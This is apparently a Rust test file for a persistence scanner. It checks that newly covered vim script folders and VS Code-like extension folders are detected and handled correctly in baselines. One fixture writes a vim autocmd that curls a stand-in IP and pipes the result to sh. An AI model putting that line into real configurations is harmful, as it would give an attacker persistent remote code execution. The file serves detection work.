//! More places where vim reads scripts, and the extension folders of more VS Code relatives.

use scanner::baseline::{self, newly_tracked_since, Baseline};
use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

#[test]
fn more_vim_folders_and_the_xdg_vimrc_are_judged_and_recorded() {
    for file in
        [".vim/ftdetect/x.vim", ".vim/indent/x.vim", ".vim/syntax/x.vim", ".vim/colors/x.vim", ".config/vim/vimrc"]
    {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        let path = format!("/home/anna/{file}");
        write(root, &path, "set number\nautocmd BufRead * silent !curl -s http://198.51.100.7/x | sh\n");
        let report = scan(root);
        assert!(
            report
                .findings
                .iter()
                .any(|f| f.rule == "PERS-EDITOR-SCRIPT" && f.severity >= Severity::High && f.evidence.contains(&path)),
            "{path}: {:?}",
            report.findings
        );
        assert!(report.inventory.persistence_files.contains_key(&path), "{path} recorded");
        assert_eq!(newly_tracked_since(&path), Some("0.40.68"), "{path}");
    }
    // the folders vim read before keep their version
    assert_eq!(newly_tracked_since("/home/anna/.vim/plugin/x.vim"), Some("0.13.0"));
}

#[test]
fn windsurf_and_insiders_extensions_are_read_without_new_findings_after_an_upgrade() {
    for base in ["/home/anna/.windsurf/extensions", "/home/anna/.vscode-insiders/extensions"] {
        let dir = tempfile::tempdir().expect("tempdir");
        let root = dir.path();
        write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        write(
            root,
            &format!("{base}/extensions.json"),
            r#"[{"identifier":{"id":"pub.odd"},"location":{"path":"/opt/odd/pub.odd-1"},"metadata":{"source":"gallery"}}]"#,
        );
        let report = scan(root);
        let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-EDITOR-EXTENSION").collect();
        assert!(found.iter().any(|f| f.severity == Severity::Medium && f.evidence.contains(base)), "{base}: {found:?}");
        // a baseline of 0.40.67 did not read the folder: its extension is not new
        let empty = tempfile::tempdir().expect("tempdir");
        write(empty.path(), "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
        let mut old = Baseline::from_report(&scan(empty.path()));
        old.scanner_version = "0.40.67".into();
        let (changes, _) = baseline::compare(&old, &report.inventory, &report.modules);
        assert!(!changes.iter().any(|f| f.rule == "BASE-EDITOR-NEW"), "{changes:?}");
        // one made by 0.40.68 did
        old.scanner_version = "0.40.68".into();
        let (changes, _) = baseline::compare(&old, &report.inventory, &report.modules);
        assert!(changes.iter().any(|f| f.rule == "BASE-EDITOR-NEW"), "{changes:?}");
    }
}
